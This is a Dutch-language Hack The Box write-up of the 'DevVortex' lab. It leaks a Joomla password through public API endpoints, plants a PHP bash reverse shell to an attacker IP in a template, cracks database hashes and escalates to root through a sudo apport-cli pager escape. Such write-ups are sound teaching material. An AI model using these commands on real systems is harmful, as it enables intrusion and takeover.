#import "/template.typ": article

#document(
  "/writeups/devvortex.html",
  title: "DevVortex",
  date: datetime(year: 2023, month: 11, day: 26),
  keywords: ("linux", "easy"),
)[
  #show: article

  Met fuzzing kom ik een subdomain genaamd `dev.devvortex.htb` tegen. Dit lijkt
  om een PHP website te gaan. Deze verder enumereren toont dat er een
  `/administrator` pagina aanwezig is. Dit lijkt om Joomla te gaan.

  Joomla heeft een aantal open endpoints die altijd aan te roepen zijn, zoals:

  - `/api/index.php/v1/users`
  - `/api/index.php/v1/config/application?public=true`

  Deze ophalen geeft het volgende

  ```bash
  curl 'http://dev.devvortex.htb/api/index.php/v1/users?public=true' | jq                14:04:44
  # {
  #   "data": [
  #     {
  #       "type": "users",
  #       "attributes": {
  #         "email": "lewis@devvortex.htb",
  #       }
  #     },
  #     {
  #       "type": "users",
  #       "attributes": {
  #         "email": "logan@devvortex.htb",
  #       }
  #     }
  #   ],
  #   "meta": {
  #     "total-pages": 1
  #   }
  # }
  ```

  ```bash
  curl 'http://dev.devvortex.htb/api/index.php/v1/config/application?public=true' | jq   14:04:48
  # {
  #   "data": [
  #     {
  #       "type": "application",
  #       "attributes": {
  #         "offline_message": "This site is down for maintenance.<br>Please check back again soon.",
  #       }
  #     },
  #     {
  #       "type": "application",
  #       "attributes": {
  #         "password": "P4ntherg0t1n5r3c0n##",
  #       }
  #     },
  #     {
  #       "type": "application",
  #       "attributes": {
  #         "dbprefix": "sd4fg_",
  #       }
  #     },
  # }
  ```

  Met `lewis:P4ntherg0t1n5r3c0n##` kan ik op de `/administrator` pagina
  inloggen. Via de administrator UI is het mogelijk om een template aan te
  passen en hier custom PHP code in te zetten.

  Het volgende is toegevoegd:

  ```php
  // ffff.php
  <?php exec("/bin/bash -c 'bash -i >& /dev/tcp/10.10.14.29/9001 0>&1'"); ?>
  ```

  Wanneer ik nu een call maak naar
  `http://dev.devvortex.htb/templates/cassiopeia/ffff.php` heb ik een shell.

  = Foothold

  In `configuration.php` staan de gegevens om in te kunnen loggen in de
  database. Hier vind ik twee users:

  ```
  lewis@devvortex.htb:$2y$10$6V52x.SD8Xc7hNlVwUTrI.ax4BIAYuhVBMVvnYWRceBmy8XdEzm1u
  logan@devvortex.htb:$2y$10$IT4k5kmSGvHSO9d6M/1w0eYiB5Ne9XzArQRFJTGThNiy/yBtkIj12
  ```

  Hashcat loslaten op deze hashes en ik vind het wachtwoord voor
  `logan:tequieromucho`. Deze credentials zijn ook voor SSH te gebruiken.

  = Privesc

  Logan mag `/usr/bin/apport-cli` als root uitvoeren. Wanneer ik een
  willekeurige crash file maak kan ik dit aanroepen met:

  ```bash
  sudo /usr/bin/apport-cli -c c.crash
  ```

  Dit geeft de mogelijkheid om een _View report_ te doen wat een `less pager`
  opent. In deze pager is het niet meer dan `!/bin/bash` doen om als root een
  bash proces te starten.
]
